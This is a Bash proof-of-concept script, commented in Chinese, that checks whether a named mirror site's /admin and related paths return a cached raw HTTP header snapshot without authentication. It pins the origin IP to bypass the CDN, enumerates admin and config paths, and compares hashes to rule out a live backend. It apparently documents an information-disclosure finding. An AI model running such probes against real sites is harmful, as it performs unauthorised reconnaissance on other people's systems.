#!/usr/bin/env bash
# 站群/镜像站：/admin、/api 未授权直出「原始上游 HTTP 响应头」快照
#   —— 泄露 Server(nginx) + 负载均衡 Set-Cookie: route=<32hex>，并判定是否静态快照
#
# 用法: T=https://www.048a.com IP=154.208.185.1 bash poc.sh
# 纪律: 必须 --noproxy '*' + --resolve 钉源站（多 A / 本机代理会造成假 200）

set -u
T="${T:-https://<TARGET_HOST>}"
IP="${IP:-<AUTH_ORIGIN_IP>}"
UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36}"
R=(--noproxy '*' -sk --resolve "${T#https://}:443:$IP" -A "$UA")

echo "=== [1] 一发定性：GET /admin ==="
curl "${R[@]}" -D ./admin_hdr.txt -o ./admin_body.bin \
     -w 'code=%{http_code} size=%{size_download} ct=%{content_type}\n' "$T/admin"
echo "--- 正文前 400B（应为 HTTP/1.1 200 OK / Server / Date / Set-Cookie: route=...）---"
head -c 400 ./admin_body.bin; echo

echo
echo "=== [2] 同族路径横向（259B 级=头快照；72B 级二进制=目录兜底）==="
for p in /admin /api /manager /system /login /config; do
  curl "${R[@]}" -o "./b${p//\//_}" \
       -w "$p  %{http_code}  %{size_download}  %{content_type}  md5=" "$T$p" >/dev/null 2>&1
  curl "${R[@]}" -o /dev/null "$T$p" 2>/dev/null
  printf '%-10s %s\n' "$p" "$(md5sum "./b${p//\//_}" | cut -d' ' -f1)"
done

echo
echo "=== [3] 静态快照判定：多次采样 md5 + 内嵌 Date/route 是否固定 ==="
for i in 1 2 3; do
  curl "${R[@]}" "$T/admin" | tee "./s$i.bin" | md5sum
done
grep -a -h -E '^(Date|Set-Cookie):' ./s*.bin
rm -f ./s*.bin

echo
echo "=== [4] 阴性对照：POST 不应改变响应 ==="
curl "${R[@]}" -X POST -H 'Content-Type: application/x-www-form-urlencoded' \
     --data 'x=1' -o ./admin_post.bin \
     -w 'POST /admin -> %{http_code} %{size_download}\n' "$T/admin"
echo "GET  md5: $(md5sum ./admin_body.bin | cut -d' ' -f1)"
echo "POST md5: $(md5sum ./admin_post.bin | cut -d' ' -f1)"

echo
echo "=== [5] 对照：带斜杠落入目录兜底（证明 /admin 是文件）==="
curl "${R[@]}" -o ./admin_slash.bin \
     -w 'GET /admin/ -> %{http_code} %{size_download} %{content_type}\n' "$T/admin/"

cat <<'EOF'

=== 判据 ===
a) GET /admin 返回 200 + application/octet-stream(;charset=gbk)，正文首行 "HTTP/1.1 200 OK"，
   含 Server / Date / Content-Length: 0 / Connection / Set-Cookie: route=<32hex> / HSTS；
b) 多次采样 md5 恒定、内嵌 Date 与 route 值不变  => 静态快照（不是 SSRF/实时代理）；
c) POST 同路径仍返回同一 md5              => 无活体后端处理；
d) GET /admin/ 返回 ~72B 二进制兜底页      => /admin（无斜杠）确实是一个文件。
参考样本（2026-11 实测）：
  外层: HTTP/2 200, content-type: application/octet-stream;charset=gbk, content-length: 259
  正文: HTTP/1.1 200 OK
        Server: nginx
        Date: <冻结时间>
        Content-Type: application/octet-stream
        Content-Length: 0
        Connection: keep-alive
        Set-Cookie: route=<REDACTED_32HEX_ROUTE_ID>; path=/
        Strict-Transport-Security: max-age=31536000
EOF